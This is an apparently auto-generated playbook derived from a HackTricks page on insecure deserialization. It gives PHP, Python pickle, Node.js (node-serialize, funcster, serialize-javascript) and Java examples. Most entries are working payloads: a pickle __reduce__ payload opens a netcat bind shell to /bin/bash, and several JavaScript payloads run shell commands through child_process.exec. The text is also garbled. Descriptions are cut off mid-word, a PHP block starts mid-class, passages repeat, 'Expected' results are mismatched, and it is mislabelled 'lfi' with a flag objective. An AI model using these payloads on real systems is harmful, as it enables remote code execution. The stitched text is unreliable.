# Deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EC2388812E8F87DE`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/deserialization/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

Serialization is understood as the method of converting an object into a format that can be preserved, with the intent of either storing the object or transmitting it as part of a communication process. This technique is commonly employed to ensure that the object can be recreated at a later time, maintaining its structure and state. Deserialization, conversely, is the process that counteracts serialization. It involves taking data that has been structured in a specific format and reconstructing it back into an object. Deserialization can be dangerous because it potentially allows attackers to manipulate the serialized data to execute harmful code or cause unexpected behavior in the applicat

## Concept

Serialization is understood as the method of converting an object into a format that can be preserved, with the intent of either storing the object or transmitting it as part of a communication process. This technique is commonly employed to ensure that the object can be recreated at a later time, maintaining its structure and state. Deserialization, conversely, is the process that counteracts serialization. It involves taking data that has been structured in a specific format and reconstructing it back into an object. Deserialization can be dangerous because it potentially allows attackers to manipulate the serialized data to execute harmful code or cause unexpected behavior in the applicat

## Objective

Reproduce the documented solution for Deserialization and recover the flag.

## Prerequisites

- Install: sudo apt-get install maven

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PHP
- PHP (command 2)
- Serializing Referenced Values
- Pickle

## Tools

burpsuite, curl, wget, netcat, python, file, git, dig, nslookup

## Phases

### analysis: PHP

In PHP, specific magic methods are utilized during the serialization and deserialization processes: sleep: Invoked when an object is being serialized. This method should return an array of the names of all properties of the object that should be serialized. It's commonly used to commit pending data or perform similar cleanup tasks. wakeup: Called when an object is being deserialized. It's used to reestablish any database connections that may have been lost during serialization and perform other

```php
s.'';
    }
    public function __toString()
    {
        echo '__toString method called';
    }
    public function __construct(){
        echo "__construct method called";
    }
    public function __destruct(){
        echo "__destruct method called";
    }
    public function __wakeup(){
        echo "__wakeup method called";
    }
    public function __sleep(){
        echo "__sleep method called";
        return array("s"); #The "s" makes references to the public attribute
    }
}

$o = new test();
$o->displaystring();
$ser=serialize($o);
echo $ser;
$unser=unserialize($ser);
$unser->displaystring();

/*
php > $o = new test();
__construct method called
__destruct method called
php > $o->displaystring();
This is a test

php > $ser=serialize($o);
__sleep method called

php > echo $ser;
O:4:"test":1:{s:1:"s";s:14:"This is a test";}

php > $unser=unserialize($ser);
__wakeup method called
__destruct method called

php > $unser->displaystring();
This is a test
*/
?>
```

**Expected:** return an array of the names of all properties of the object that should be serialized.

### analysis: PHP (command 2)

In PHP, specific magic methods are utilized during the serialization and deserialization processes: sleep: Invoked when an object is being serialized. This method should return an array of the names of all properties of the object that should be serialized. It's commonly used to commit pending data or perform similar cleanup tasks. wakeup: Called when an object is being deserialized. It's used to reestablish any database connections that may have been lost during serialization and perform other

```php
class MyClass {
    private $property;

    public function __unserialize(array $data): void {
        $this->property = $data['property'];
        // Perform any necessary tasks upon deserialization.
    }
}
```

**Expected:** return an array of the names of all properties of the object that should be serialized.

### analysis: Serializing Referenced Values

If for some reason you want to serialize a value as a reference to another value serialized you can:

```php
param1 =& $o->param22;
$o->param = "PARAM";
$ser=serialize($o);
```

### analysis: **Pickle**

When the object gets unpickle, the function _\_\_reduce\_\ will be executed.\ When exploited, server could return an error. For more information about escaping from pickle jails check: {% content-ref url="../../generic-methodologies-and-resources/python/bypass-python-sandboxes/" %} bypass-python-sandboxes {% endcontent-ref %}

```python
import pickle, os, base64
class P(object):
    def __reduce__(self):
        return (os.system,("netcat -c '/bin/bash -i' -l -p 1234 ",))
print(base64.b64encode(pickle.dumps(P())))
```

**Expected:** return an error.

### analysis: JS Magic Functions

JS doesn't have "magic" functions like PHP or Python that are going to be executed just for creating an object. But it has some functions that are frequently used even without directly calling them such as toString, valueOf, toJSON.\ If abusing a deserialization you can compromise these functions to execute other code (potentially abusing prototype pollutions) you could execute arbitrary code when they are called. Another "magic" way to call a function without calling it directly is by compromis

```javascript
// If you can compromise p (returned object) to be a promise
// it will be executed just because it's the return object of an async function:
async function test_resolve() {
  const p = new Promise(resolve => {
    console.log('hello')
    resolve()
  })
  return p
}

async function test_then() {
  const p = new Promise(then => {
    console.log('hello')
    return 1
  })
  return p
}

test_ressolve()
test_then()
//For more info: https://blog.huli.tw/2022/07/11/en/googlectf-2022-horkos-writeup/
```

**Expected:** returned by an async function (promise).

### analysis: [node-serialize](https://www.npmjs.com/package/node-serialize)

This library allows to serialise functions. Example: The serialised object will looks like: You can see in the example that when a function is serialized the _$$ND_FUNC$$_ flag is appended to the serialized object. Inside the file node-serialize/lib/serialize.js you can find the same flag and how the code is using it. As you may see in the last chunk of code, if the flag is found eval is used to deserialize the function, so basically user input if being used inside the eval function. However, ju

```javascript
var y = {
 "rce": function(){ require('child_process').exec('ls /', function(error, stdout, stderr) { console.log(stdout) })},
}
var serialize = require('node-serialize');
var payload_serialized = serialize.serialize(y);
console.log("Serialized: \n" + payload_serialized);
```

**Expected:** {"rce":"_$$ND_FUNC$$_function(){ require('child_process').exec('ls /', function(error, stdout, stderr) { console.log(stdout) })}"}

### analysis: [node-serialize](https://www.npmjs.com/package/node-serialize) (command 2)

This library allows to serialise functions. Example: The serialised object will looks like: You can see in the example that when a function is serialized the _$$ND_FUNC$$_ flag is appended to the serialized object. Inside the file node-serialize/lib/serialize.js you can find the same flag and how the code is using it. As you may see in the last chunk of code, if the flag is found eval is used to deserialize the function, so basically user input if being used inside the eval function. However, ju

```javascript
var serialize = require('node-serialize');
var test = {"rce":"_$$ND_FUNC$$_function(){ require('child_process').exec('ls /', function(error, stdout, stderr) { console.log(stdout) }); }()"};
serialize.unserialize(test);
```

**Expected:** {"rce":"_$$ND_FUNC$$_function(){ require('child_process').exec('ls /', function(error, stdout, stderr) { console.log(stdout) })}"}

### analysis: [node-serialize](https://www.npmjs.com/package/node-serialize) (command 3)

This library allows to serialise functions. Example: The serialised object will looks like: You can see in the example that when a function is serialized the _$$ND_FUNC$$_ flag is appended to the serialized object. Inside the file node-serialize/lib/serialize.js you can find the same flag and how the code is using it. As you may see in the last chunk of code, if the flag is found eval is used to deserialize the function, so basically user input if being used inside the eval function. However, ju

```javascript
var serialize = require('node-serialize');
var test = '{"rce":"_$$ND_FUNC$$_require(\'child_process\').exec(\'ls /\', function(error, stdout, stderr) { console.log(stdout) })"}';
serialize.unserialize(test);
```

**Expected:** {"rce":"_$$ND_FUNC$$_function(){ require('child_process').exec('ls /', function(error, stdout, stderr) { console.log(stdout) })}"}

### analysis: [funcster](https://www.npmjs.com/package/funcster)

A noteworthy aspect of funcster is the inaccessibility of standard built-in objects; they fall outside the accessible scope. This restriction prevents the execution of code that attempts to invoke methods on built-in objects, leading to exceptions such as "ReferenceError: console is not defined" when commands like console.log() or require(something) are used. Despite this limitation, restoration of full access to the global context, including all standard built-in objects, is possible through a

```javascript
funcster = require("funcster");
//Serialization
var test = funcster.serialize(function() { return "Hello world!" })
console.log(test) // { __js_function: 'function(){return"Hello world!"}' }

//Deserialization with auto-execution
var desertest1 = { __js_function: 'function(){return "Hello world!"}()' }
funcster.deepDeserialize(desertest1)
var desertest2 = { __js_function: 'this.constructor.constructor("console.log(1111)")()' }
funcster.deepDeserialize(desertest2)
var desertest3 = { __js_function: 'this.constructor.constructor("require(\'child_process\').exec(\'ls /\', function(error, stdout, stderr) { console.log(stdout) });")()' }
funcster.deepDeserialize(desertest3)
```

### analysis: [**serialize-javascript**](https://www.npmjs.com/package/serialize-javascript)

The serialize-javascript package is designed exclusively for serialization purposes, lacking any built-in deserialization capabilities. Users are responsible for implementing their own method for deserialization. A direct use of eval is suggested by the official example for deserializing serialized data: If this function is used to deserialize objects you can easily exploit it: For more information read this source.

```javascript
function deserialize(serializedJavascript){
  return eval('(' + serializedJavascript + ')');
}
```

### analysis: [**serialize-javascript**](https://www.npmjs.com/package/serialize-javascript) (command 2)

The serialize-javascript package is designed exclusively for serialization purposes, lacking any built-in deserialization capabilities. Users are responsible for implementing their own method for deserialization. A direct use of eval is suggested by the official example for deserializing serialized data: If this function is used to deserialize objects you can easily exploit it: For more information read this source.

```javascript
var serialize = require('serialize-javascript');
//Serialization
var test = serialize(function() { return "Hello world!" });
console.log(test) //function() { return "Hello world!" }

//Deserialization
var test = "function(){ require('child_process').exec('ls /', function(error, stdout, stderr) { console.log(stdout) }); }()"
deserialize(test)
```

### analysis: Black Box

For black box testing, look for specific signatures or "Magic Bytes" that denote java serialized objects (originating from ObjectInputStream): Hexadecimal pattern: AC ED 00 05. Base64 pattern: rO0. HTTP response headers with Content-type set to application/x-java-serialized-object. Hexadecimal pattern indicating prior compression: 1F 8B 08 00. Base64 pattern indicating prior compression: H4sIA. Web files with the .faces extension and the faces.ViewState parameter. Discovering these patterns in a

Documented artifact:
javax.faces.ViewState=rO0ABXVyABNbTGphdmEubGFuZy5PYmplY3Q7kM5YnxBzKWwCAAB4cAAAAAJwdAAML2xvZ2luLnhodG1s

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/deserialization/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
